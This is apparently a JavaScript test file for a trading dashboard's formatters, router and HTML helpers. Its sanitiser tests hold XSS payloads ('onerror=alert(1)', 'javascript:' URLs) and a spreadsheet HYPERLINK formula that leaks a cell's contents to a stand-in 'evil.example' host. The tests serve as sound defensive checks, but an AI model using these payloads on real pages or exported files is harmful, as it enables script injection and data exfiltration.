// Formatting and routing helpers every page relies on.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { load, cpu } from './_load.mjs';

const MD = load(['js/util.js', 'js/router.js']);
const U = MD.util, R = MD.router;

test('money: two decimals everywhere, dust without a sign, compact columns without cents from $1,000', () => {
  assert.equal(U.fmtUsd(1234.5), '$1,234.50');
  assert.equal(U.fmtUsd(-0.0738), '-$0.07');
  assert.equal(U.fmtUsd(0.000716, { sign: true }), '<$0.01');
  assert.equal(U.fmtUsd(-0.004), '<$0.01');
  assert.equal(U.fmtUsd(0), '$0.00');
  assert.equal(U.fmtUsd(12.3, { sign: true }), '+$12.30');
  assert.equal(U.fmtUsd(9159.76, { compact: true }), '$9,160');
  assert.equal(U.fmtUsd(10234, { compact: true }), '$10.2K');
  assert.equal(U.fmtUsd(1.63929e12, { compact: true }), '$1.64T', 'a market cap in trillions');
  assert.equal(U.fmtUsd(2.9171e11, { compact: true }), '$291.71B');
  assert.equal(U.fmtUsd(536.18, { compact: true }), '$536.18');
  assert.equal(U.fmtUsd(0, { compact: true }), '$0');
  assert.equal(U.fmtUsd(2.5e6, { compact: true }), '$2.50M');
  assert.equal(U.fmtUsd(-1532.1, { dp: 0 }), '-$1,532');
});

test('a figure that is not known is a dash in every formatter, a true zero stays a zero, and sums and sorts go on', () => {
  const f = { fmtUsd: (v) => U.fmtUsd(v), signed: (v) => U.fmtUsd(v, { sign: true }), compact: (v) => U.fmtUsd(v, { compact: true }), fmtPrice: (v) => U.fmtPrice(v), tick: (v) => U.fmtPrice(v, '0.01'), fmtNum: (v) => U.fmtNum(v), fmtQty: (v) => U.fmtQty(v), lot: (v) => U.fmtQty(v, '0.001'), fmtCompact: (v) => U.fmtCompact(v), fmtPct: (v) => U.fmtPct(v) };
  for (const [name, fmt] of Object.entries(f)) for (const v of [null, undefined, NaN, Infinity, '', 'n/a', {}, false]) assert.equal(fmt(v), '—', name + ' of ' + String(v));
  const zero = { fmtUsd: '$0.00', signed: '$0.00', compact: '$0', fmtPrice: '0.000000', tick: '0.00', fmtNum: '0.00', fmtQty: '0', lot: '0.000', fmtCompact: '0.0', fmtPct: '0.00%' };
  for (const [name, fmt] of Object.entries(f)) for (const v of [0, '0', '0.0', '0.000000000']) assert.equal(fmt(v), zero[name], name);
  assert.equal(U.known('12.5'), 12.5); assert.equal(U.known(0), 0); assert.equal(U.known(undefined), null);
  assert.equal(U.sum([{ v: '2' }, { v: null }, {}], (r) => U.num(r.v)), 2); assert.deepEqual(U.sortBy([3, null, 1], (v) => U.num(v)), [null, 1, 3]);
});

test('percent, drawdown and durations', () => {
  assert.equal(U.fmtPct(-12.345), '-12.35%');
  assert.equal(U.fmtPct(3, { sign: true, dp: 1 }), '+3.0%');
  // not known: "—", never "0.00%"; a tiny negative never reads "-0"
  for (const v of [null, undefined, NaN, Infinity, '']) assert.equal(U.fmtPct(v), '—');
  assert.equal(U.fmtPct('1.5'), '1.50%');
  assert.equal(U.fmtNum(-0.0004, 0), '0'); assert.equal(U.fmtNum(-0.04, 1), '0.0'); assert.equal(U.fmtNum(-1.26, 1), '-1.3');
  assert.equal(U.fmtQty(-0.0000001), '0'); assert.equal(U.fmtQty(-0.5, '0.01'), '-0.50');
  assert.equal(U.ratioFmt(-0.001, 1), '0.0'); assert.equal(U.ratioFmt(-2.25, 1), '-2.3');
  // a negative price at the decimals of its size, as a positive one
  assert.equal(U.fmtPrice(-12.5), '-12.50'); assert.equal(U.fmtPrice(12.5), '12.50'); assert.equal(U.fmtPrice(-0.0000001), '0.000000');
  assert.equal(U.fmtDd(0.004), '<0.01%');
  assert.equal(U.fmtDd(null), '—');
  assert.equal(U.fmtDuration(90 * 1000), '2m');
  assert.equal(U.fmtDuration(3 * 3600000), '3.0h');
  assert.equal(U.fmtCountdown(26 * 3600000 + 5 * 60000), '1d 2h'); assert.deepEqual([61000, 59000, 0].map(U.fmtCountdown), ['1m', '<1m', '<1m'], 'the last minute is not "in 0m"');
});

test('dates: schedules drop the current year', () => {
  const now = new Date();
  const t = new Date(now.getFullYear(), 8, 22, 23, 0).getTime();
  assert.equal(U.fmtWhen(t), 'Sep 22, 23:00');
  assert.match(U.fmtWhen(new Date(now.getFullYear() - 1, 0, 2, 3, 4).getTime()), /^Jan 2, \d{4} 03:04$/);
});

test('dates: a per-day chart\'s bucket is named by its UTC day, whatever the local time zone', () => {
  assert.equal(U.fmtDayUTC(Date.UTC(2026, 9, 1)), 'Oct 1, 2026 (UTC day)');
  assert.equal(U.fmtDayUTC(Date.UTC(2026, 9, 1, 23, 59)), 'Oct 1, 2026 (UTC day)');
});

test('addresses and ids', () => {
  assert.equal(U.isAddress('0x2f46c3fce6bda596c2771bca618c4f69ae3e56b2'), true);
  assert.equal(U.isAddress('0x2f46'), false);
  assert.equal(U.isUuid('01a06b74-185a-765c-8593-c1e044cf79e0'), true);
  assert.equal(U.shortAddr('0x2f46c3fce6bda596c2771bca618c4f69ae3e56b2'), '0x2f46…56b2');
  assert.equal(U.decodeBytes32('0x7072696d61727900000000000000000000000000000000000000000000000000'), 'primary');
});

test('a subaccount\'s name shows only where it reads as text: nothing that turns the text around it, nothing invisible', () => {
  const hex = (s) => '0x' + Buffer.from(s, 'utf8').toString('hex').padEnd(64, '0'), of = (n) => U.subName({ name: n });
  for (const n of ['primary', 'Müller 2', '主账户', 'حساب', 'می‌خواهم', '👨‍👩‍👧', '❤️', 'a\u200bb']) { assert.equal(of(n), n); assert.equal(of(hex(n)), n, n + ', as the exchange stores it'); }
  for (const n of ['', '   ', '\u202egnidart', 'main\u2066', 'a\u0007b', '\u200b\u200d', '\u2060', '\u3164', '\ufeff', '\u{e0041}', 'x\ufffd']) { assert.equal(of(n), null, escape(n)); assert.equal(of(hex(n)), null, escape(n)); }
  assert.equal(of('0xff'), null, 'not UTF-8'); assert.equal(U.subName(null), null);
  assert.match(U.subLabel({ id: '01a1654c-0000', name: '\u200b', createdAt: Date.UTC(2026, 9, 22, 12) }), /^#1 · 01a1654c… · since /);
});

test('router: paths, params, and a stray "%" in a pasted link does not throw', () => {
  const r = R.parse('#/account?address=0xabc&sub=1&tab=live');
  assert.equal(r.name, 'account'); assert.equal(r.path, '/account'); assert.deepEqual(r.params, { address: '0xabc', sub: '1', tab: 'live' });
  assert.equal(R.parse('#/copytrade/sim/').path, '/copytrade/sim');
  assert.equal(R.parse('#/').name, 'home');
  assert.deepEqual(R.parse('#/tax?note=100%').params, { note: '100%' });
  assert.equal(R.url('/leaderboard', { interval: '7d', empty: '', none: null }), '#/leaderboard?interval=7d');
});

// a few lines of DOM: enough for the router's element per page and what a page writes into it
class RtEl { constructor() { this.kids = []; this.className = ''; this.style = {}; this.dataset = {}; this.classList = { add: (c) => { this.className = c; } }; }
  get firstChild() { return this.kids[0] || null; } appendChild(c) { this.kids.push(c); return c; } removeChild(c) { this.kids.splice(this.kids.indexOf(c), 1); return c; } addEventListener() {} }
const withRouter = async (fn) => {
  globalThis.Node = RtEl; globalThis.document = { createElement: () => new RtEl(), createTextNode: (t) => ({ t }) };
  globalThis.location = { hash: '#/' };
  const prevRoot = R.root; R.root = Object.assign(new RtEl(), { scrollTop: 0, scrollHeight: 0, clientHeight: 0 });
  try { await fn(); } finally { delete globalThis.Node; delete globalThis.document; delete globalThis.location; R.root = prevRoot; R.current = null; R.ctx = null; }
};

test('router: dispatch ignores an unchanged route, reload mounts the page again (a Retry button)', () => withRouter(async () => {
  location.hash = '#/retrytest';
  let mounts = 0; R.pages.retrytest = { mount: () => { mounts++; } };
  try {
    await R.dispatch(); assert.equal(mounts, 1);
    await R.dispatch(); assert.equal(mounts, 1, 'same route: nothing');
    await R.reload(); assert.equal(mounts, 2, 'reload mounts again');
  } finally { delete R.pages.retrytest; }
}));

test('router: a page left while it loads finishes off the screen, and what it starts after that is stopped at once', () => withRouter(async () => {
  let release, late = null;
  R.pages.slow = { mount: async (root, route, ctx) => { await new Promise((r) => { release = r; }); root.appendChild(new RtEl()); late = 'running'; ctx.onCleanup(() => { late = 'stopped'; }); throw new Error('a read after the page was left'); } };
  R.pages.fast = { mount: (root) => { root.appendChild(new RtEl()); } };
  try {
    location.hash = '#/slow'; const first = R.dispatch();
    location.hash = '#/fast'; await R.dispatch();
    const shown = R.root.firstChild;
    assert.equal(R.root.kids.length, 1); assert.equal(shown.className, 'route'); assert.equal(shown.kids.length, 1, 'the new page is on screen, in an element of its own');
    release(); await first;
    assert.equal(R.root.kids.length, 1); assert.equal(R.root.firstChild, shown, 'the left page wrote into its own element, not over the new page');
    assert.equal(shown.kids.length, 1, 'and its failure is not shown on the new page');
    assert.equal(late, 'stopped', 'a cleanup registered after leaving runs at once (a timer or a subscription started late)');
  } finally { delete R.pages.slow; delete R.pages.fast; }
}));

// just enough of a DOM for U.h: it records what gets written, so a refusal shows as a property left empty
class FakeNode {}
class FakeText extends FakeNode { constructor(t) { super(); this.data = t; } }
class FakeEl extends FakeNode {
  constructor(tag) {
    super(); this.tagName = tag; this.attrs = {}; this.kids = []; this.on = {}; this.className = ''; this.id = ''; this.style = {}; this.dataset = {};
    this.href = ''; this.src = ''; this.action = ''; this.title = ''; this.innerHTML = ''; this.outerHTML = ''; this.srcdoc = ''; this.onclick = null;
    this.classList = { add: (c) => { this.className += (this.className ? ' ' : '') + c; } };
  }
  setAttribute(k, v) { this.attrs[k] = String(v); }
  addEventListener(t, f) { (this.on[t] = this.on[t] || []).push(f); }
  appendChild(c) { this.kids.push(c); return c; }
}
const withDom = (fn) => {
  globalThis.Node = FakeNode; globalThis.document = { createElement: (t) => new FakeEl(t), createTextNode: (t) => new FakeText(t) };
  try { fn(); } finally { delete globalThis.Node; delete globalThis.document; }
};

test('h(): an object where text belongs cannot write markup, script handlers or script URLs', () => withDom(() => {
  // what an untyped API field could hand over in h()'s second place
  const a = U.h('div.rules', JSON.parse('{"innerHTML":"<img src=x onerror=alert(1)>","outerHTML":"<b>","srcdoc":"<script>","html":"<img>"}'));
  assert.equal(a.innerHTML, ''); assert.equal(a.outerHTML, ''); assert.equal(a.srcdoc, ''); assert.deepEqual(a.attrs, {}); assert.equal(a.className, 'rules');
  const b = U.h('a', { onclick: 'alert(1)', onmouseover: 'alert(2)', OnFocus: 'alert(3)' });
  assert.equal(b.onclick, null); assert.deepEqual(b.on, {}); assert.deepEqual(b.attrs, {});
  const heard = [], c = U.h('button', { onclick: (e) => heard.push(e) }), e = { type: 'click', currentTarget: c };
  assert.deepEqual(Object.keys(c.on), ['click']); for (const f of c.on.click) f(e); assert.deepEqual(heard, [e], 'a function is still a listener');
  for (const bad of ['javascript:alert(1)', ' JaVaScRiPt:alert(1)', 'java\tscript:alert(1)', 'java\nscript:alert(1)', '\u0000javascript:alert(1)', 'data:text/html,<script>alert(1)</script>', 'vbscript:msgbox(1)']) {
    const el = U.h('a', { href: bad, src: bad, action: bad, formaction: bad });
    assert.equal(el.href, '', bad); assert.equal(el.src, '', bad); assert.equal(el.action, '', bad); assert.deepEqual(el.attrs, {}, bad);
  }
  for (const ok of ['#/predict', '/a/0x7c7565ad321ad3df118738fb16ea3bfd416334de', 'agent/copy-agent.mjs', '?x=1', 'https://polymarket.com/event/x', 'http://127.0.0.1:8790/status', 'blob:https://example.test/0b1c']) assert.equal(U.h('a', { href: ok }).href, ok, ok);
  assert.equal(U.h('a', { href: '#/x', title: 't', target: '_blank' }).attrs.target, '_blank', 'other attributes still go through');
}));

test('kid(): a value passed on as h()\'s second argument is text unless it is a node, a list or nothing', () => withDom(() => {
  const obj = { innerHTML: '<img>' }; const node = U.h('span');
  assert.equal(U.kid(obj), '[object Object]'); assert.equal(U.kid(12), '12'); assert.equal(U.kid('BTC-USD'), 'BTC-USD');
  assert.equal(U.kid(node), node); assert.equal(U.kid(null), null); assert.deepEqual(U.kid(['a']), ['a']);
  const el = U.h('div.tick', U.kid(obj)); assert.equal(el.innerHTML, ''); assert.equal(el.kids[0].data, '[object Object]');
}));

test('throttle(): a device clock set back meanwhile does not hold the calls until the old time comes round again', () => {
  const now0 = Date.now, timer0 = globalThis.setTimeout; let now = 1e12, waits = [], n = 0; Date.now = () => now; globalThis.setTimeout = (fn, ms) => { waits.push(ms); return 0; };
  try {
    const f = U.throttle(() => n++, 3000); f(); assert.equal(n, 1); now += 1000; f(); assert.deepEqual([n, waits], [1, [2000]], 'inside its span the last call waits for the rest of it');
    now -= 3600000; f(); assert.equal(n, 2, 'an hour back: it runs at once'); now += 1000; f(); assert.deepEqual([n, waits], [2, [2000, 2000]]);
  } finally { Date.now = now0; globalThis.setTimeout = timer0; }
});

test('since(): how long ago; a moment in the future (the clock was set back) is long ago, one never set is no age', () => {
  const now0 = Date.now; Date.now = () => 5000; try { assert.deepEqual([U.since(4000), U.since(5000), U.since(9000), U.since(0)], [1000, 0, Infinity, 5000]); assert.equal(U.since(undefined) < 60000, false); } finally { Date.now = now0; }
});

test('csvCell(): quoting, and text that a spreadsheet would run as a formula is defused; numbers are left alone', () => {
  assert.equal(U.csvCell('=HYPERLINK("https://evil.example/?"&A2,"details")'), '"\'=HYPERLINK(""https://evil.example/?""&A2,""details"")"');
  assert.equal(U.csvCell('+1 555'), "'+1 555");
  assert.equal(U.csvCell('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(U.csvCell('-2+3'), "'-2+3");
  assert.equal(U.csvCell('\tcmd'), "' cmd");
  assert.equal(U.csvCell('\r=1'), "' =1");
  // a line break or the other separator inside a text cannot begin a cell of its own
  assert.equal(U.csvCell('Rain?\r\n=1+1'), 'Rain? =1+1'); assert.equal(U.csvCell('Rain?;=1+1'), '"Rain?,=1+1"'); assert.equal(U.csvCell('Rain?;=1+1', ';'), '"Rain?;=1+1"');
  for (const n of ['-12.5', '-0.000001', '+3', '0', '1.5e+21', '-.5']) assert.equal(U.csvCell(n), n, n);
  assert.equal(U.csvCell(-3), '-3'); assert.equal(U.csvCell(0), '0');
  assert.equal(U.csvCell('BTC-USD'), 'BTC-USD'); assert.equal(U.csvCell('a, b'), '"a, b"'); assert.equal(U.csvCell(null), ''); assert.equal(U.csvCell(undefined), '');
});

test('ntfy: generated topics are long and random, guessable ones are flagged, servers must be https (http only locally)', () => {
  const AL = load(['js/copy/alerts.js']).alerts;
  const t = AL.newTopic(); assert.match(t, /^md-[a-z2-9]{24}$/); assert.notEqual(t, AL.newTopic()); assert.equal(AL.topicWarning(t), null);
  assert.match(AL.topicWarning('meridian'), /short/);
  assert.match(AL.topicWarning('meridian-alerts-2026'), /words/); assert.match(AL.topicWarning('MeridianAlertsForMe'), /words/);
  assert.equal(AL.topicWarning('x7Kq-9vPz_2mWn4Rb8Ls'), null); assert.equal(AL.topicWarning(''), null);
  assert.ok(cpu(() => AL.topicWarning('a'.repeat(5000) + '!')) < 200, 'no catastrophic backtracking');
  for (const s of ['https://ntfy.sh', 'https://push.example.org/', 'http://localhost:8080', 'http://127.0.0.1']) assert.equal(AL.serverOk(s), true, s);
  for (const s of ['http://ntfy.sh', 'http://192.168.1.5', 'ntfy.sh', 'javascript:alert(1)', '']) assert.equal(AL.serverOk(s), false, s);
  // what the page itself may push to: ntfy.sh or this machine (the CSP names no other host); any https server suits the agent
  for (const s of ['https://ntfy.sh', 'https://ntfy.sh/', 'http://localhost:8080', 'http://127.0.0.1', 'https://localhost:2586']) assert.equal(AL.pageServerOk(s), true, s);
  for (const s of ['https://push.example.org/', 'https://ntfy.sh.evil.example', 'https://ntfy.sh:8443', 'http://ntfy.sh', '']) assert.equal(AL.pageServerOk(s), false, s);
});

test('toast: a polite live region screen readers read out, shown 1.6 s by default and as long as asked (B41)', (t) => {
  // a DOM just big enough for U.h and U.toast
  class El { constructor(tag) { this.tagName = tag; this.attrs = {}; this.cls = new Set(); this.style = {}; this.dataset = {}; this.kids = []; this.textContent = ''; this.classList = { add: (k) => this.cls.add(k), remove: (k) => this.cls.delete(k) }; } setAttribute(k, v) { this.attrs[k] = String(v); } appendChild(x) { this.kids.push(x); return x; } addEventListener() {} }
  const saved = { document: globalThis.document, Node: globalThis.Node };
  globalThis.Node = El; globalThis.document = { createElement: (tag) => new El(tag), createTextNode: (s) => s, body: new El('body') };
  t.mock.timers.enable({ apis: ['setTimeout'] });
  try {
    U.toast('Copied');
    const el = globalThis.document.body.kids[0];
    assert.ok(el.cls.has('toast') && el.cls.has('show'));
    assert.deepEqual([el.attrs.role, el.attrs['aria-live'], el.attrs['aria-atomic']], ['status', 'polite', 'true']);
    t.mock.timers.tick(1599); assert.ok(el.cls.has('show')); t.mock.timers.tick(1); assert.ok(!el.cls.has('show'), 'gone after 1.6 s');
    // a warning stays about six seconds; a new message replaces the old one and restarts the clock
    U.toast('incomplete · Downloaded x-INCOMPLETE.csv', 6000);
    assert.equal(el.textContent, 'incomplete · Downloaded x-INCOMPLETE.csv'); assert.equal(globalThis.document.body.kids.length, 1, 'one element, reused');
    t.mock.timers.tick(5999); assert.ok(el.cls.has('show')); t.mock.timers.tick(1); assert.ok(!el.cls.has('show'));
  } finally { Object.assign(globalThis, saved); }
});

test('favorites: a name of its own (trimmed, capped, removable) that survives re-adding; reorder moves only the given ones within their places', () => {
  const mem = new Map();
  const saved = globalThis.localStorage;
  globalThis.localStorage = { getItem: (k) => (mem.has(k) ? mem.get(k) : null), setItem: (k, v) => mem.set(k, String(v)), removeItem: (k) => mem.delete(k) };
  try {
    let events = 0; const off = U.on('favorites', () => { events++; });
    const fav = (c) => ({ subaccountId: c, address: '0x' + c.repeat(40), name: 'primary' });
    for (const c of ['e', 'd', 'c', 'b', 'a']) U.favorites.add(fav(c));   // newest first: a b c d e
    assert.deepEqual(U.favorites.list().map((f) => f.subaccountId), ['a', 'b', 'c', 'd', 'e']);
    U.favorites.setLabel('c', '  Market   maker  ');
    assert.equal(U.favorites.list().find((f) => f.subaccountId === 'c').label, 'Market maker');
    U.favorites.setLabel('b', 'x'.repeat(50));
    assert.equal(U.favorites.list().find((f) => f.subaccountId === 'b').label.length, U.FAV_LABEL_MAX);
    U.favorites.setLabel('b', '   ');
    assert.equal('label' in U.favorites.list().find((f) => f.subaccountId === 'b'), false, 'an empty name takes it off');
    // the first three shown, reordered: the others keep their places
    U.favorites.reorder(['c', 'a', 'b']);
    assert.deepEqual(U.favorites.list().map((f) => f.subaccountId), ['c', 'a', 'b', 'd', 'e']);
    // ids that are not favorites, and repeats, change nothing else
    U.favorites.reorder(['e', 'zz', 'd', 'e']);
    assert.deepEqual(U.favorites.list().map((f) => f.subaccountId), ['c', 'a', 'b', 'e', 'd']);
    // a subset that is not contiguous keeps the places it held
    U.favorites.reorder(['d', 'c']);
    assert.deepEqual(U.favorites.list().map((f) => f.subaccountId), ['d', 'a', 'b', 'e', 'c']);
    // unfavorited and added again keeps nothing, but re-adding an existing one keeps its name
    U.favorites.add(fav('c'));
    assert.equal(U.favorites.list()[0].label, 'Market maker');
    U.favorites.toggle(fav('c')); U.favorites.toggle(fav('c'));
    assert.equal(U.favorites.list()[0].label, undefined);
    assert.ok(events >= 10);
    off();
    mem.set('md.favorites.v1', '{"not":"a list"}');
    assert.deepEqual(U.favorites.list(), []);
  } finally { globalThis.localStorage = saved; }
});

test('money and counts: a figure that rounds to 1,000 of its unit takes the next one, and a sign follows the figure as written', () => {
  assert.equal(U.fmtUsd(999950, { compact: true }), '$1.00M');
  assert.equal(U.fmtUsd(999949, { compact: true }), '$999.9K');
  assert.equal(U.fmtUsd(999994999, { compact: true }), '$999.99M');
  assert.equal(U.fmtUsd(12345, { compact: true, sign: true }), '+$12.3K');
  assert.equal(U.fmtUsd(-0.004, { compact: true }), '$0.00', 'a loss that rounds to nothing has no minus');
  assert.equal(U.fmtUsd(0.003, { compact: true, sign: true }), '$0.00');
  assert.equal(U.fmtUsd(-0.3, { dp: 0, sign: true }), '$0');
  assert.equal(U.fmtUsd(-0.07), '-$0.07'); assert.equal(U.fmtUsd(0.004), '<$0.01');
  assert.equal(U.fmtCompact(999950), '1.0M'); assert.equal(U.fmtCompact(999.96), '1.0K'); assert.equal(U.fmtCompact(-1234), '-1.2K'); assert.equal(U.fmtCompact(42.25), '42.3');
  assert.equal(U.fmtDuration(59.6e3), '1m'); assert.equal(U.fmtDuration(3599e3), '1.0h'); assert.equal(U.fmtDuration(86300e3), '1.0d'); assert.equal(U.fmtDuration(30e3), '30s');
});

test('an age with no time known is "—", not "20750d ago"', () => {
  assert.equal(U.fmtAgo(null), '—'); assert.equal(U.fmtAgo(undefined), '—'); assert.equal(U.fmtAgo(0), '—');
  assert.equal(U.fmtAgo(Date.now() - 90000), '1m ago');
});
